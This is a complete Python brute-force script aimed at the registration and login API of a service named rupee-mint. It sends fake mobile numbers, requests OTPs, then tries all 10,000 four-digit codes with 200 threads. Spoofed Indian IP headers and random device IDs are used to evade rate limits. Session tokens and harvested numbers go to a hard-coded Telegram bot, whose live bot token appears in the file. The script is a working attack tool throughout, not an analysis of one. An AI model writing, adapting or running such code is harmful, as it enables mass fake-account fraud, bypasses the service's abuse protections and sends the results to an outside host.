# ─── AUTO PACKAGE INSTALLER ───────────────────────────────────────────────
import subprocess
import sys
import importlib

def install_and_import(package):
    try:
        importlib.import_module(package)
    except ImportError:
        print(f"Installing {package}...")
        subprocess.check_call([sys.executable, "-m", "pip", "install", package, "-q"])
        print(f"{package} installed.")

install_and_import("requests")

# ─── IMPORTS ──────────────────────────────────────────────────────────────
import requests
import json
import os
import time
import random
import uuid
import secrets
import threading
import traceback
from concurrent.futures import ThreadPoolExecutor, as_completed

# ─── CONFIG ────────────────────────────────────────────────────────────────
TARGET_RPS     = 300          
WORKERS        = 200          
RANGE_START    = 0
RANGE_END      = 10000
SUCCESS_FILE   = "lalualpha.txt"
MAX_RETRIES    = 20
RETRY_BACKOFF  = 0.5
LOGIN_CHECKPOINTS = {3000, 5000, 7000, 9000}

# TELEGRAM CONFIG
TG_BOT_TOKEN = "9111575938:AAEr5lJwlmBKDAGjqXg0o-ZvTE2hAqzf9Lk"
TG_USER_ID   = "983457960"

REGISTER_URL   = "https://admin.rupee-mint.com/api/auth/register"
LOGIN_URL      = "https://admin.rupee-mint.com/api/auth/login"
SEND_OTP_URL   = "https://admin.rupee-mint.com/api/auth/send_otp"
PASSWORD       = "shinan@9A"
# ───────────────────────────────────────────────────────────────────────────

# ─── COLORS ───────────────────────────────────────────────────────────────
BOLD   = "\033[1m"
RESET  = "\033[0m"
RED    = "\033[31m"
GREEN  = "\033[32m"
YELLOW = "\033[33m"
CYAN   = "\033[36m"

# ─── TELEGRAM NOTIFIER ────────────────────────────────────────────────────
def send_telegram(message: str):
    """Sends a message to the configured Telegram bot."""
    url = f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": TG_USER_ID,
        "text": message,
        "parse_mode": "HTML"
    }
    try:
        requests.post(url, json=payload, timeout=5)
    except Exception:
        pass

def send_telegram_file(filepath: str, caption: str):
    """Sends a document to the Telegram bot."""
    url = f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendDocument"
    try:
        with open(filepath, "rb") as f:
            files = {"document": f}
            data = {"chat_id": TG_USER_ID, "caption": caption}
            requests.post(url, data=data, files=files, timeout=10)
    except Exception as e:
        print(f"\n[Telegram] Failed to send file: {e}")

# ─── HELPER FUNCTIONS ─────────────────────────────────────────────────────
INDIA_IPV6_PREFIXES = ["2402", "2405", "2409"]

def random_india_ipv6():
    prefix = random.choice(INDIA_IPV6_PREFIXES)
    blocks = [f"{random.randint(0, 0xffff):x}" for _ in range(7)]
    return prefix + ":" + ":".join(blocks)

def generate_number() -> str:
    return random.choice(["8", "7", "9"]) + "".join(random.choices("0123456789", k=9))

def gen_fcm_token(length: int = 22) -> str:
    alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
    return "".join(secrets.choice(alphabet) for _ in range(length))

def gen_device_ids():
    return {
        "X-Device-Advertising-ID": str(uuid.uuid4()),
        "X-Device-ID"            : "".join(c.upper() if secrets.randbelow(2) else c for c in str(uuid.uuid4())),
        "X-Device-Android-ID"    : secrets.token_hex(8),
    }

SUCCESS_PATH = os.path.abspath(SUCCESS_FILE)

def check_writable():
    d = os.path.dirname(SUCCESS_PATH) or "."
    try:
        probe = os.path.join(d, ".write_probe")
        with open(probe, "w") as f: f.write("x")
        os.remove(probe)
        return True, None
    except Exception as e:
        return False, e

def save_number(mobile):
    try:
        with open(SUCCESS_PATH, "a", encoding="utf-8") as f:
            f.write(f"{mobile}\n")
            f.flush()
            os.fsync(f.fileno())
        return True
    except Exception:
        return False

def is_success(data):
    if not isinstance(data, dict) or data.get("code") != 1: return False
    dobj = data.get("data")
    if not isinstance(dobj, dict): return False
    token, userinfo = dobj.get("token"), dobj.get("userinfo")
    return (isinstance(token, str) and len(token) > 0) or (isinstance(userinfo, dict) and len(userinfo) > 0)

class RateLimiter:
    def __init__(self, rps):
        self.interval = 1.0 / rps
        self.next = time.time()
        self.lock = threading.Lock()
    def wait(self):
        with self.lock:
            now = time.time()
            if self.next < now: self.next = now
            s = self.next - now
            self.next += self.interval
        if s > 0: time.sleep(s)

# ─── KAGGLE SAFE SPINNER ──────────────────────────────────────────────────
class Spinner:
    def __init__(self):
        self.stop_event = threading.Event()
        self.lock = threading.Lock()
        self.msg = "Starting..."
        self.thread = threading.Thread(target=self._run, daemon=True)
    def start(self): self.thread.start()
    def _run(self):
        while not self.stop_event.is_set():
            with self.lock: m = self.msg
            sys.stdout.write(f"\r{m} \033[K")
            sys.stdout.flush()
            time.sleep(0.5)
        sys.stdout.write("\r\033[K")
        sys.stdout.flush()
    def update(self, msg):
        with self.lock: self.msg = msg
    def stop(self):
        self.stop_event.set()
        self.thread.join(timeout=1.0)

def print_perm(msg, color=CYAN):
    sys.stdout.write(f"\n{BOLD}{color}{msg}{RESET}\n")
    sys.stdout.flush()

# ─── CORE LOGIC ───────────────────────────────────────────────────────────
def run_single_attempt():
    MOBILE    = generate_number()
    FCM_TOKEN = gen_fcm_token()
    device_ids = gen_device_ids()
    limiter = RateLimiter(TARGET_RPS)
    
    STATIC_IP = random_india_ipv6()
    
    stop   = threading.Event()
    lock   = threading.Lock()
    found  = None
    sent   = 0
    stats  = {"ok": 0, "fail": 0, "err": 0, "locked": 0, "retried": 0, "login_ok": 0}
    checked_checkpoints = set()
    checkpoint_lock = threading.Lock()
    
    global_terminate = threading.Event()
    
    base_payload = {
        "mobile": MOBILE, "password": PASSWORD, "repassword": PASSWORD,
        "invite_code": "", "fcm_token": FCM_TOKEN, "click_id": "pb_a0wkki6onscbelyofrnqx9crtfmj"
    }

    def make_headers():
        return {
            'User-Agent': "ktor-client", 'Connection': "Keep-Alive",
            'Accept': "application/json", 'Content-Type': "application/json",
            'os': "android", 'version': "5", 'version-name': "1.7",
            'language': "en", 'channel': "official",
            'X-Device-Schema-Version': "1",
            'Client-IP': STATIC_IP, 'X-Forwarded-For': STATIC_IP,
            'X-Real-IP': STATIC_IP, 'X-Client-IP': STATIC_IP,
            'X-Originating-IP': STATIC_IP, 'X-Remote-IP': STATIC_IP,
            'X-Remote-Addr': STATIC_IP, 'Forwarded': f"for={STATIC_IP}",
            **device_ids,
        }

    session = requests.Session()
    session.headers.update(make_headers())

    spinner = Spinner()
    spinner.start()

    def do_login(reason: str) -> bool:
        nonlocal found
        spinner.update(f"[{MOBILE}] Trying login ({reason})...")
        try:
            payload = {"mobile": MOBILE, "password": PASSWORD, "captcha": None, "fcm_token": FCM_TOKEN}
            r = None
            for try_no in range(1, MAX_RETRIES + 1):
                try:
                    r = session.post(LOGIN_URL, json=payload, timeout=10)
                    break
                except requests.RequestException:
                    time.sleep(RETRY_BACKOFF * try_no)
            if r is None: return False
            data = r.json()
            if is_success(data):
                with lock:
                    stats["login_ok"] += 1
                    if not stop.is_set():
                        found = MOBILE
                        stop.set()
                saved = save_number(MOBILE)
                
                dobj, info = data.get("data") or {}, (data.get("data") or {}).get("userinfo") or {}
                
                tg_msg = (
                    f"✅ <b>LOGIN SUCCESS</b>\n"
                    f"<b>Mobile:</b> <code>{MOBILE}</code>\n"
                    f"<b>Token:</b> <code>{dobj.get('token')}</code>\n"
                    f"<b>User ID:</b> {info.get('id')}"
                )
                send_telegram(tg_msg)
                
                time.sleep(0.2)
                print_perm("=" * 70, GREEN)
                print_perm(f"✅ LOGIN SUCCESS — mobile={MOBILE}", GREEN)
                print_perm(f"   TOKEN : {dobj.get('token')}", GREEN)
                print_perm(f"   USER  : id={info.get('id')}", GREEN)
                print_perm(f"   Saved : {'number appended' if saved else 'WRITE FAILED'}", GREEN)
                print_perm("=" * 70, GREEN)
                return True
            return False
        except Exception:
            return False

    def handle_checkpoint(cp: int) -> bool:
        if stop.is_set() or not checkpoint_lock.acquire(blocking=False): return False
        try:
            with lock:
                if cp in checked_checkpoints: return False
                checked_checkpoints.add(cp)
            return do_login(f"checkpoint {cp}")
        finally:
            checkpoint_lock.release()

    def attempt(i):
        nonlocal found, sent
        if stop.is_set() or global_terminate.is_set(): return
        with lock: current_sent = sent
        for cp in LOGIN_CHECKPOINTS:
            if current_sent >= cp:
                with lock: already = cp in checked_checkpoints
                if not already and handle_checkpoint(cp): return
        if stop.is_set() or global_terminate.is_set(): return

        captcha = f"{i:04d}"
        payload = {**base_payload, "captcha": captcha}
        r = None
        for try_no in range(1, MAX_RETRIES + 1):
            if stop.is_set() or global_terminate.is_set(): return
            limiter.wait()
            try:
                r = session.post(REGISTER_URL, json=payload, timeout=10)
                break
            except requests.RequestException:
                with lock: stats["retried"] += 1
                time.sleep(RETRY_BACKOFF * try_no)

        if r is None:
            with lock: stats["err"] += 1
            return
        with lock: sent += 1
        if stop.is_set() or global_terminate.is_set(): return

        try: data = r.json()
        except ValueError:
            with lock: stats["err"] += 1
            return
            
        msg = (data.get("msg") or "").lower()

        if is_success(data):
            with lock:
                stats["ok"] += 1
                if not stop.is_set():
                    found = MOBILE
                    stop.set()
            saved = save_number(MOBILE)
            
            dobj, info = data.get("data") or {}, (data.get("data") or {}).get("userinfo") or {}
            
            tg_msg = (
                f"✅ <b>REGISTER SUCCESS</b>\n"
                f"<b>Mobile:</b> <code>{MOBILE}</code>\n"
                f"<b>Captcha:</b> {captcha}\n"
                f"<b>Token:</b> <code>{dobj.get('token')}</code>"
            )
            send_telegram(tg_msg)

            time.sleep(0.2)
            print_perm("=" * 70, GREEN)
            print_perm(f"✅ REGISTER SUCCESS — captcha = {captcha}", GREEN)
            print_perm(f"   MOBILE: {MOBILE}", GREEN)
            print_perm(f"   TOKEN : {dobj.get('token')}", GREEN)
            print_perm(f"   USER  : id={info.get('id')}", GREEN)
            print_perm(f"   Saved : {'number appended' if saved else 'WRITE FAILED'}", GREEN)
            print_perm("=" * 70, GREEN)
            return

        # Check for the specific network lock error
        if "too many registrations from the current network" in msg:
            with lock:
                stats["locked"] += 1
                stop.set()
                global_terminate.set()
            time.sleep(0.2)
            print_perm("=" * 70, RED)
            print_perm(f"🚫 NETWORK LOCKED at {captcha}: {data.get('msg')}", RED)
            print_perm("=" * 70, RED)
            return

        # Other generic lockouts
        if r.status_code == 429 or any(k in msg for k in ("too many", "locked", "blocked", "attempts exceeded", "try again later")):
            with lock:
                stats["locked"] += 1
                stop.set()
            time.sleep(0.2)
            print_perm("=" * 70, RED)
            print_perm(f"🚫 LOCKED at {captcha}: {data.get('msg')}", RED)
            print_perm("=" * 70, RED)
            return

        with lock:
            stats["fail"] += 1
            sent_count = sent
        spinner.update(f"[{MOBILE}] {sent_count:04d} tried | Last: {captcha} ✗ fail")

    # ── Send OTP (Retry Loop) ──
    otp_ok = False
    while not otp_ok:
        spinner.update(f"[{MOBILE}] Sending OTP...")
        try:
            r_otp = session.post(SEND_OTP_URL, json={"mobile": MOBILE, "event": "register"}, timeout=10)
            
            # Try to parse JSON
            try:
                otp_data = r_otp.json()
                err_msg = otp_data.get("msg", "").lower()
            except ValueError:
                otp_data = {}
                err_msg = ""
            
            # Check for terminal network lock
            if "too many registrations from the current network" in err_msg:
                global_terminate.set()
                print_perm(f"🚫 NETWORK LOCKED during Send OTP: {err_msg}", RED)
                spinner.stop()
                session.close()
                return True # Signal main loop to send file

            # Check for success
            if r_otp.status_code == 200 and otp_data.get("code") == 1:
                otp_ok = True
            else:
                # Failed to send (but not network locked) - wait and retry
                spinner.update(f"[{MOBILE}] Send OTP failed. Retrying in 3s...")
                time.sleep(3)
                
        except requests.RequestException:
            # Network exception - wait and retry
            spinner.update(f"[{MOBILE}] OTP Net Error. Retrying in 3s...")
            time.sleep(3)

    # ── Brute-force ──
    start = time.time()
    with ThreadPoolExecutor(max_workers=WORKERS) as ex:
        futures = [ex.submit(attempt, i) for i in range(RANGE_START, RANGE_END)]
        for f in as_completed(futures):
            if stop.is_set() or global_terminate.is_set():
                for g in futures: g.cancel()
                break
            try: f.result()
            except Exception: pass
    elapsed = time.time() - start
    
    stop.set()
    spinner.stop()
    session.close()

    print_perm(f"Cycle complete for {MOBILE} in {elapsed:.1f}s (Reg: {stats['ok']}, Login: {stats['login_ok']})", CYAN)

    if stats["ok"] == 0 and stats["login_ok"] == 0 and not global_terminate.is_set():
        do_login("final fallback")
        
    return global_terminate.is_set()

# ─── MAIN ─────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    ok, err = check_writable()
    if not ok:
        print(f"❌ SUCCESS_FILE not writable: {SUCCESS_PATH} — {err!r}")
        sys.exit(1)

    print(f"🚀 Starting Kaggle Brute-Force")
    print(f"Target  : {RANGE_START}–{RANGE_END-1} @ {TARGET_RPS} req/s, {WORKERS} workers")
    print(f"File    : {SUCCESS_PATH}")
    print(f"Waiting for network lock to send file...\n")

    try:
        while True:
            should_stop = run_single_attempt()
            if should_stop:
                print_perm("\n🛑 NETWORK LOCK DETECTED. Sending file to Telegram and stopping.", RED)
                time.sleep(2)
                send_telegram_file(SUCCESS_FILE, f"📁 Accounts found before network lock ({time.strftime('%H:%M:%S')})")
                print_perm("✅ File sent. Script stopped.", GREEN)
                break
            time.sleep(0.5)
    except KeyboardInterrupt:
        print_perm("\nStopped by user.", RED)
        sys.exit(0)
    except Exception as e:
        print_perm(f"\n❌ CRASH: {e!r}", RED)
        traceback.print_exc()
        print_perm("Attempting to send file after crash...", YELLOW)
        send_telegram_file(SUCCESS_FILE, "📁 Crash Report - Last successful numbers")